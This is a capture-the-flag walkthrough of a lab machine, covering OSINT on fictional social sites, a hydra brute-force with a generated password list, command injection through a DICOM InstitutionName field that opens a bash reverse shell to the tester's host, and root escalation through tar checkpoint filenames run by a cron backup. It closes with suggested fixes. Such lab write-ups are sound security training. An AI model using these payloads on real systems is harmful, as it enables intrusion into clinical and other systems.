# SQ3: Doctor's Orders
### Help Sheriff Hashley find out what's wrong with Dr. Will.
#### OSINT + Priv Esc medium difficulty.

## 🎯Objectives 
```
□Somebody is targeting the **clinic**. Use OSINT to figure out who.
□Dig up more information on this user across Cypher Creek cyberspace.
□Trace the attacker's footprints.
□Retrace how he got into the clinic's system.
□Repeat the break-in and capture the user flag.
□Take full control of the machine and capture the root flag.
```
So the objectives give us a good path to work through to capture the flags.

Starting with nmap gave us 3 ports
```
22/tcp    open  ssh
8080/tcp  open  http-proxy
11112/tcp open  dicom
```
WIth only public keys for SSH, 8080 is the obvious start point, but 11112 DICOM was definitely something to check on later
```
11112/tcp open  dicom
| dicom-ping: 
|   dicom: DICOM Service Provider discovered!
|_  config: Called AET check enabled
```
## Digging for OSINT

A search of the IP using :8080, brought up the local town website named The CypherCreek Cyberspace which included a fun little downhill ski arcade game called Ransommit Run which added a slight distraction to the real work I was supposed to be doing.

Back on track links to PeakBook social platform, Trekkie fitness track app, Handle Hunter user search and The Town Cryer message board presented lots of OSINT material to play with.

One person that stood out was the runner. He said he’d used his own password since day dot and has a strange interest in late night running around the medical practice. Nothing suspicious here then!

One chat under Tech Corner discusses password managers which is where our friend the runner confesses his loave of sensible security measures "Managers? No thanks. I've used the same login for years and it's served me fine everywhere I go. If you can't remember your own password that's your problem, not mine. Never written down, never forgotten."

User Phil replies with a very handy way to put together a password list for this very scenario - too kind Phil, what would your mother say.
The runner uses the same user across multiple platforms which made it easy to connect the profiles

The useful clue was that the same person turned up across several sites and said he reused his login. I checked that in the room and confirmed the PeakBook account could be accessed. It took a while, but it made the lesson stick. The posts gave away enough context to make a reusable password a much easier target.

```zsh
# search for password clues
sudo cewl -d 1 -m 4 -o --lowercase http://target ip port and/path/to/RidgeRunner_84 -w base_words.txt

# caps & append
python3 -c '
words = [w.strip() for w in open("base_words.txt") if w.strip()]
years = [str(y) for y in range(1960, 2027)]
out = set()
for w in words:
    for base in (w, w.capitalize()):
        for y in years:
            out.add(f"{base}{y}")
open("passwords.txt", "w").write("\n".join(sorted(out)) + "\n")
print(f"Generated {len(out)} passwords")
'

# apply with a user list
hydra -l RidgeRunner_84 -P passwords.txt <target ip> -s <port> http-post-form "/peakbook/:login=^USER^&password=^PASS^:Incorrect email/username or password."


PeakBook login check: one valid credential found
password: [redacted]
```

We got access to PeakBook which revealed the runner’s real name was based on a film about a footballer Ben Dit, yes becks!

Somewhat unsurprisingly Ben has a friend connection with our good friend the Dr... sadly it was to extort him, and Doc Will provides a photograph of an image scanner screen.

<img src="/var/home/g5live/Projects/Cybersec/ctf_walkthroughs/THM_SQ3_AE_Calling.png"/>

That photo gave me the room’s first answer. The **Called AE Title** was the archive’s name, and the **Calling AE Title** belonged to the scanner. I’d been looking at the web app up to that point, so this brought me back to the DICOM service I’d spotted on port 11112. A DICOM echo checks whether the two ends can talk. It doesn’t prove that the archive handles uploaded files safely.


## What happens to the metadata?

This is where things got tricky for me, still fairly new to exploits anyway, I started by seeing what I could find online regarding any known vulnerabilities with DICOM and AE titles. This led me to a potential candidate in April of this year (2026), yet it wasn't clear how I would be able to retrieve any data injected.

Luckily for you, I wasted hours of my life looking so you don't have too ...I starting with a receiver on my own Kali box and two harmless DICOM samples. Both transfers reported success. The Secondary Capture file threw a metadata warning, but it was accepted and the test institution name was still there when I read the stored copy back.

```zsh
# input taken from the screenshot
echoscu -v <target ip> <port> -aet <calling ae> -aec <called ae>

# minimal DICOM file with a placeholder name and institution
mkdir -p ~/sq3_thm && cd ~/sq3_thm
cat <<'EOF' > sample.dump
(0008,0016) UI =
(0008,0018) UI
(0008,0060) CS [ ]
(0008,0080) LO [     ]
(0010,0010) PN [  ^  ]
(0010,0020) LO [     ]
EOF

dump2dcm sample.dump sample.dcm

# outputs
Local store response: Success (CT sample)
Local store response: Success (Secondary Capture sample, metadata warning)
Stored test institution name: preserved
```

It took some playing around to get find the right commands, basically its about command injection on the DICOM C-STORE.

It proved a useful sanity check though as I could follow a field from the original file through the transfer and into storage. In the room, the archive’s custom processing treated the institution name as shell input - a field meant to say which clinic sent the image ended up affecting what the server ran.

So I knew the prompt would be stored, I didn't yet know if I could do anything to active any injected instructions though. I ended up scipting a python3 command directly from my console using pydicom and a simple payload as part of a new dcm file, with a basic listener on another terminal.
```zsh
# part of the payload file
ds.InstitutionName = ';nohup bash -c \"bash -i>&/dev/tcp/<my own ip>/<port> 0>&1\" &'

# and this is what I used to run it
storescu -v -aet <calling ae> -aec <called ae> <target ip> <port> /inject.dcm
```

The result confirmed execution under the archive’s service account, and with some basic commands, I could collect the user flag. THM{   _           _    _      }

## How backups changed the picture

So I have access to the archive account, time to look at what else handled its files. 

The backup stood out as somewhere I could write to as there were limited other locations, even though I could read and execute a lot of files and directories. I noticed the backup trusted filenames in a way that let them affect the archiving command.

That opened up the boundary between the service account and root, allowing me to collect the final flag.

```zsh
# create the exploit script in the writable archive directory
cat > /var/lib/orthanc/archive/exploit.sh << 'EOF'
cp /<path>/<file.txt> /var/lib/orthanc/archive/flag.txt; chmod 644 flag.txt
EOF
chmod +x /var/lib/orthanc/archive/exploit.sh

# create tar checkpoint triggers
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh exploit.sh'

# wait for the cron job (every 5 minutes)
cat /var/lib/orthanc/archive/flag.txt
 THM{       _       _   _     }
```

## What I’d fix

The thing that stuck with me was how ordinary the inputs looked. A clinic name and a filename are both just data. It's important to keep DICOM metadata out of shell commands, and make the backup treat archive filenames as literal inputs. I’d also run the backup with only the permissions it needs, keeping the archive service away from backup credentials and configuration. On the web side, unique passwords, MFA and login throttling each address different parts of what happened on PeakBook, ironically (or not) highlighted by some of the residents themselves.

